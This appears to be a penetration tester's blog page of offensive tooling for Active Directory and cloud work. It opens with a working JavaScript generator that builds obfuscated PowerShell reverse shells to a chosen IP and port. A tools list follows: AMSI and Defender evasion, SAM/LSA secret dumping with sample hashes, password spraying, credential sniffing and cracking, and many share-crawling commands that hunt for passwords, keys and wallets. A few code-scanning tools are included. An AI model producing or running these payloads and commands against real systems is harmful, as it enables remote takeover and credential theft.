---
# the default layout is 'page'
icon: fas fa-tools
order: 5
---
# AD Mindmap 
[Repo Link](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg)

# Powershell Payload Gen
<div class="container">
    <div class="row">
        <div class="col-md-6">
            <form>
                <div class="form-group">
                    <label for="ip">IP Address</label>
                    <input type="text" class="form-control" id="ip" placeholder="191.168.x.x" />
                </div>
                <div class="form-group">
                    <label for="port">Port</label>
                    <input type="text" class="form-control" id="port" placeholder="9001" />
                </div>
                <button type="button" class="btn btn-primary mt-2" onclick="generateCode()">Generate</button>
            </form>
        </div>
    </div>
    <div class="row mt-4" id="outputContainer" style="display: none;">
        <div class="col-12">
            <div id="output" class="p-3 bg-dark text-white rounded" style="white-space: pre-wrap; font-family: monospace;"></div>
        </div>
    </div>
</div>

<script>
    function getRandomVariable() {
        const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
        let varName = '';
        for (let i = 0; i < Math.floor(Math.random() * 5) + 5; i++) {
            varName += chars[Math.floor(Math.random() * chars.length)];
        }
        return varName;
    }

    function generateByteArray(variableName) {
        return `[byte[]]$${variableName} = New-Object byte[] 65535;`;
    }

    function generateCode() {
        const ip = document.getElementById("ip").value;
        const port = document.getElementById("port").value;

        if (!ip || !port) {
            alert("Please enter both IP and port");
            return;
        }

        const varClient = getRandomVariable();
        const varStream = getRandomVariable();
        const varBytes = getRandomVariable();
        const varData = getRandomVariable();
        const varSendback = getRandomVariable();
        const varSendback2 = getRandomVariable();
        const varSendbyte = getRandomVariable();
        const varI = getRandomVariable();
        const varEncoding = Math.random() < 0.5 ? "ASCII" : "UTF8";
        const flushMethod = Math.random() < 0.5 ? "$stream.Flush();" : "[System.Threading.Thread]::Sleep(100);";

        const byteArrayInit = generateByteArray(varBytes);

        const powershellTemplate = `
$${varClient}=New-Object System.Net.Sockets.TCPClient("${ip}",${port});$${varStream}=$${varClient}.GetStream();${byteArrayInit}while(($${varI}=$${varStream}.Read($${varBytes},0,$${varBytes}.Length)) -ne 0){$${varData}=(New-Object -TypeName System.Text.${varEncoding}Encoding).GetString($${varBytes},0,$${varI});$${varSendback}=try{iex $${varData} 2>&1 | Out-String}catch{\$_};$${varSendback2}=$${varSendback}+"[>] ";$${varSendbyte}=([text.encoding]::${varEncoding}).GetBytes($${varSendback2});$${varStream}.Write($${varSendbyte},0,$${varSendbyte}.Length);${flushMethod}};$${varClient}.Close();
        `.replace(/\s+/g, ' ').replace(/\s?;\s?/g, ';').replace(/\s?{\s?/g, '{').trim();

        document.getElementById("output").innerText = powershellTemplate;
        document.getElementById('outputContainer').style.display = 'block';
    }
</script>



# 🛠 Tools Collection

<details>
<summary><strong>🛠 PowerShell Payload Generator Tool</strong></summary>

- Always generate unique random words in the payload.
- AMSI Bypass.
- Fast & efficient.

**Repo link:** [link](https://github.com/0xmrsecurity/All_Fast/blob/main/Generate-Payload/windows/Sl0t.sh)

### Usage
```bash
./Sl0t.sh --lhost 192.168.x.x --lport 9001 --sport 8000
```

</details>

<details>
<summary><strong>🌐 IOXIDResolver</strong></summary>

- Resolve all IP addresses of the machine (IPv4 and IPv6 both).
- Resolve all interface addresses.
- Also resolve the hostname.

**Repo link:** [link](https://github.com/mubix/IOXIDResolver/blob/main/IOXIDResolver.py)

### Usage
```bash
python3 IOXIDResolver.py -t 192.168.xx.xx
```

</details>

<details>
<summary><strong>🥅 NetSpray</strong></summary>

- Spray passwords and hashes across all protocols.

**Repo link:** [link](https://github.com/0xmrsecurity/NetExec-Stuff)

### Usage
```bash
NetSpray <protocols|all> <targets> -u <username> [-p <password> | -H <hash>]
```

</details>

<details>
<summary><strong>🌐 username-anarchy</strong></summary>

- Generate variations of usernames.

**Repo links:**
- [username-anarchy](https://github.com/urbanadventurer/username-anarchy)
- [GenUser_list](https://github.com/0xmrsecurity/All_Fast/blob/main/Generate-Userlist/GenUser_list.sh)

### Usage
```bash
./username-anarchy -i users.txt > valid-user.lst
```

```bash
./GenUser_list.sh -h
*****************************************
*           GenUser_list.sh             *
*****************************************
Usage: ./GenUser_list.sh -i input_user.lst
```

</details>

<details>
<summary><strong>🌐 KeyTabExtract</strong></summary>

- Extract credentials from a keytab file.

**Repo link:** [KeyTabExtract](https://github.com/sosdave/KeyTabExtract/blob/master/keytabextract.py)

### Usage
```bash
python3 keytabextract.py /path/to/krb5.keytab
```

**Example Output:**
```bash
└─# python3 keytabextract.py /home/0xmr/krb5.keytab
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : AI.LOC
        SERVICE PRINCIPAL : UUCP$/
        NTLM HASH : fa1a60293357xxxxxe99b306e406537
        AES-256 HASH : 6de7510ba5a852dc1dea141a8bda6xxxxxx25db6d04a133713feaddbbc19f6ba8
        AES-128 HASH : 5dde7468f96xxxxxfb326cb09ac28ee0
```

</details>

<details>
<summary><strong>🌐 trufflehog</strong></summary>

- Find .git file leaks.

**Repo link:** [trufflehog](https://github.com/trufflesecurity/trufflehog)

### Usage
```bash
trufflehog file://$(pwd)   # Scans the current directory for Git leaks
```

</details>

<details>
<summary><strong>🌐 PCredz && netcredz</strong></summary>

- PCredz is a tool written in Python that can extract cleartext credentials such as credit card numbers, POP, SMTP, FTP, Kerberos AS-REQ hashes from a network packet capture or a live interface.

**Repo links:**
- [PCredz](https://github.com/lgandx/PCredz)
- [netcredz](https://raw.githubusercontent.com/joey-melo/netcredz/refs/heads/main/netcredz.py)

### Usage
```bash
# Extract secrets
./pcredz -f file.pcap
hashcat -m 5600 NTLMv2.txt /usr/share/wordlists/rockyou.txt

# Focus on cleartext credentials only
./pcredz -f capture.pcap --disable NTLM --disable Kerberos

./pcredz -i eth0 -v      # Capture live interface

# netcredz
python3 netcredz.py -f capture.pcap
```

</details>

<details>
<summary><strong>🚈 silph.exe</strong></summary>

- This tool can bypass and dump all secrets such as SAM hashes, LSA, and DCC2 hashes.
- Non-detectable by Defender.

**Repo link:** silph.exe

### Usage
```powershell
PS C:\Users\Administrator\Desktop> ./silph.exe -dcc2 -lsa -sam

███████╗██╗██╗     ██████╗ ██╗  ██╗
██╔════╝██║██║     ██╔══██╗██║  ██║
███████╗██║██║     ██████╔╝███████║
╚════██║██║██║     ██╔═══╝ ██╔══██║
███████║██║███████╗██║     ██║  ██║
╚══════╝╚═╝╚══════╝╚═╝     ╚═╝  ╚═╝
    Stealthy In-Memory Password Harvester

  "Well… I think I wanted to be like Eris."
[*] Dumping local SAM hashes
Name: Administrator
RID: 500
NT: 2dfe3378335xxxxxx764e581b856a662a

Name: DefaultAccount
RID: 503
NT: <empty>

Name: WDAGUtilityAccount
RID: 504
NT: 58f8e0214xxxxxxbc2c5f82fb7cb47ca1
Name: tyler
RID: 1008
NT: 1fceba8xxxxxxxxx15fb40e29c86b01f6

Name: sshd
RID: 1009
NT: f450335b6xxxxxxxxx1d44aa53bafb591

[*] Dumping LSA Secrets
[*] DPAPI_SYSTEM
dpapi_machinekey: 0x0e88ce11d311dxxxxx22ac2708a4d707e00be
dpapi_userkey: 0x8b68be9ef724xxxxxxxxx3559e10078e36e8ab32
[*] NL$KM
NL$KM: 0x8dd28e6754cxxxxxxx953b95b46a2b366
```

</details>

<details>
<summary><strong>🐒 Ip2cloud & ip2provider</strong></summary>

- Both tools help us to find the vendor IP and where it is hosted, such as AWS, GCP, Azure, etc.

**Repo links:**
- [ip2cloud GitHub](https://github.com/devanshbatham/ip2cloud)
- [ip2provider GitHub](https://github.com/oldrho/ip2provider)

### Usage
```bash
echo $IP | ip2cloud
```

```bash
./ip2provider.py $IP
```

</details>

<details>
<summary><strong>⛷️ cloudfox</strong></summary>

- CloudFox helps you gain situational awareness in unfamiliar cloud environments.
- It's an open-source command-line tool created to help penetration testers and other offensive security professionals find exploitable attack paths in cloud infrastructure.

**Repo link:** [Cloudfox GitHub](https://github.com/BishopFox/cloudfox)

### Usage
```bash
# Create a profile
aws configure --profile <profile-name>

# Run some pentesting tasks
cloudfox aws --profile <profile-name> all-checks

cloudfox aws inventory
cloudfox aws principals
cloudfox aws all-checks
```

</details>

<details>
<summary><strong>☁️ pmapper</strong></summary>

- AWS IAM privilege escalation / permissions graphing tool.
- Builds a graph of principals and their effective permissions.
- Helps identify privilege escalation paths and visualize IAM relationships.

### Usage

```bash
# Create the graph for a specific profile and region(s)
pmapper --profile <PROFILE> graph create --include-regions <REGION>

# Visualize the graph (SVG output)
pmapper --account <ACCOUNT_ID> visualize --filetype svg

# Example
pmapper --account 950639281904 visualize --filetype svg
```

</details>

<details>
<summary><strong>💀 dsnap</strong></summary>

- Gold-mine tool to find snapshots and download them (EBS: they're like virtual machine hard disks).

**Repo link:** [dsnap](https://github.com/dsnap/dsnap)  
**Resources Blog:** [link](https://www.techwithtyler.dev/cloud-security/tools/dsnap)

### Usage
```bash
# Configure profile
aws configure --profile <PROFILE_NAME>

# List snapshot IDs
dsnap --profile <PROFILE_NAME> --region <AWS_REGION> list

# Download snapshots
dsnap --profile <PROFILE_NAME> --region <AWS_REGION> get <SNAPSHOT_ID>
```

</details>

<details>
<summary><strong>⛷️ Snyk && OpenGrep</strong></summary>

- Gold-mine tool for source code review. Find open vulnerabilities in open-source code.

### Snyk Usage
```bash
# Scan current directory files
snyk code test .

# Normal scan
snyk test
```

### OpenGrep Usage
```bash
# Auto scan
opengrep scan --config auto .

# Scan OWASP TOP 10
opengrep scan --config p/owasp-top-ten .

# Scan Python files for vulnerabilities
opengrep scan --config p/python file.py

# Scan JavaScript files for vulnerabilities
opengrep scan --config p/javascript file.js
```

</details>

<details>
<summary><strong>🕷️ MANSPIDER</strong></summary>

- MANSPIDER is a tool that allows us to crawl through network shares to find cleartext credentials. It uses regex filters to identify passwords saved within file types such as docx, xlsx, xml, etc.

### Flags
- `-c` → content regex parser (content like pass, cred, api)
- `-e` → file extension parser (extension like txt, py, exe, conf)
- `-f` → file name parser (file names like file1, file2, file3)

### Usage Examples
```bash
# Searching for filenames with creds
manspider $IP -c uid description deleteAllUsers Domain Server Dump BindPass BindUser Pass User passw password passwd pwd credentials creds secret user fresher token apikey api_key connectionstring conn_str -e py sh rb ps1 xlsx csv docx pdf txt xml json yaml yml ini conf cfg properties env log md rtf odt -d $DOMAIN -u '$USER' -p '$PASS'

# Searching for spreadsheets with *password* in the filename
manspider $IP -f passw pass password passwd pwd cred creds secret secrets token tokens auth login logon key keys -e xlsx csv ods tsv xlsm xls -d $DOMAIN -u $USER -p $PASSWD

# Searching for documents containing passwords
manspider $IP -c passw password passwd pwd credentials creds secret token apikey api_key connectionstring conn_str -e xlsx csv docx pdf txt xml json yaml yml ini conf cfg properties env log md rtf odt -d $DOMAIN -u $USER -p $PASSWD

# Searching for SSH keys
manspider $IP -e ppk rsa pem ssh pub asc gpg pgp -o -f id_rsa id_dsa id_ecdsa id_ed25519 id_xmss known_hosts authorized_keys -d $DOMAIN -u $USER -p $PASSWD
manspider $IP -e '' -c 'BEGIN .{1,10} PRIVATE KEY' -d $DOMAIN -u $USER -p $PASSWD

# Searching for password manager files
manspider $IP -e kdbx kdb 1pif agilekeychain opvault lpd dashlane psafe3 enpass bwdb msecure stickypass pwm rdb safe zps pmvault mywallet jpass pwmdb kwallet keeweb pass -d $DOMAIN -u $USER -p $PASSWD

# Searching for certificates & crypto material
manspider $IP -e pfx pk12 pkcs12 pkcs8 pem key crt cer csr jks keystore keys der p12 p7b p7c p8 spc pvk snk aes -d $DOMAIN -u $USER -p $PASSWD

# Searching for config & environment files (high-value targets)
manspider $IP -e conf cfg ini env properties yaml yml toml xml json -c passw password passwd secret token apikey connection -d $DOMAIN -u $USER -p $PASSWD

# Searching for backup & sensitive archive files
manspider $IP -f backup bak old dump shadow ntds sam system security -e zip tar gz 7z rar bak bkp old sql dump -d $DOMAIN -u $USER -p $PASSWD

# Searching for browser-stored credentials
manspider $IP -f logins cookies places history -e sqlite db json -d $DOMAIN -u $USER -p $PASSWD

# Searching for VPN / RDP / Network config files
manspider $IP -e ovpn rdp pcf vpn -f vpn rdp remote gateway -d $DOMAIN -u $USER -p $PASSWD

# Searching for scripts that may contain hardcoded creds
manspider $IP -e ps1 psm1 bat cmd sh bash zsh py rb pl vbs js ts -c passw password passwd secret token apikey credential -d $DOMAIN -u $USER -p $PASSWD
```

</details>

<details>
<summary><strong>🫍 ADSense</strong></summary>

- Map important things in AD.

**Repo link:** [ADSense](https://github.com/investigato/ADSense)

### Usage
```bash
adsense -d google.local -u user -p 'password' --dc $IP
adsense -d google.local -u user -p 'password' --dc $IP --ldaps
```

</details>

<details>
<summary><strong>🤖 Crawlofduty</strong></summary>

- Map important things in AD shares.

**Repo link:** [crawlofduty](https://github.com/investigato/crawlofduty)

### Usage
```bash
crawlofduty -d $DOMAIN -u USER -p 'PASS' -i $DOMAIN
crawlofduty -u '$USER' -p '$PASS' -d $DOMAIN -r -k --target-ip $FQDN --show
crawlofduty -u '$USER' -p '$PASS' -d $DOMAIN -r -k --target-ip $FQDN --yolo
```

</details>

<details>
<summary><strong>🐕‍🦺 GriffonAD</strong></summary>

- Map BloodHound data.

**Repo link:** [GriffonAD](https://github.com/shellinvictus/GriffonAD)

### Usage
```bash
griffon *.json
griffon bloodhound.zip
```

</details>
